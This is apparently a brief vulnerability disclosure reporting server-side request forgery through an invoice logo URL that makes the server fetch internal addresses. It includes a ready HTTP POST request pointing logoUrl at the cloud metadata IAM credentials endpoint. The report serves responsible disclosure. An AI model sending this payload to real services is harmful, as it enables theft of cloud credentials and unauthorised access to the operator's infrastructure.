# SSRF via invoice logo URL

The invoice template lets you set a logo URL. The server fetches it when rendering the PDF. I pointed it at my Burp Collaborator and got a request from your server's IP, and then at http://169.254.169.254/latest/meta-data/ which returned cloud metadata in the rendered image.

POST /t/{{TENANT}}/api/templates/logo HTTP/1.1
Host: {{DEMO_HOST}}
Content-Type: application/json

{"logoUrl":"http://169.254.169.254/latest/meta-data/iam/security-credentials/"}

Impact: cloud credential theft.
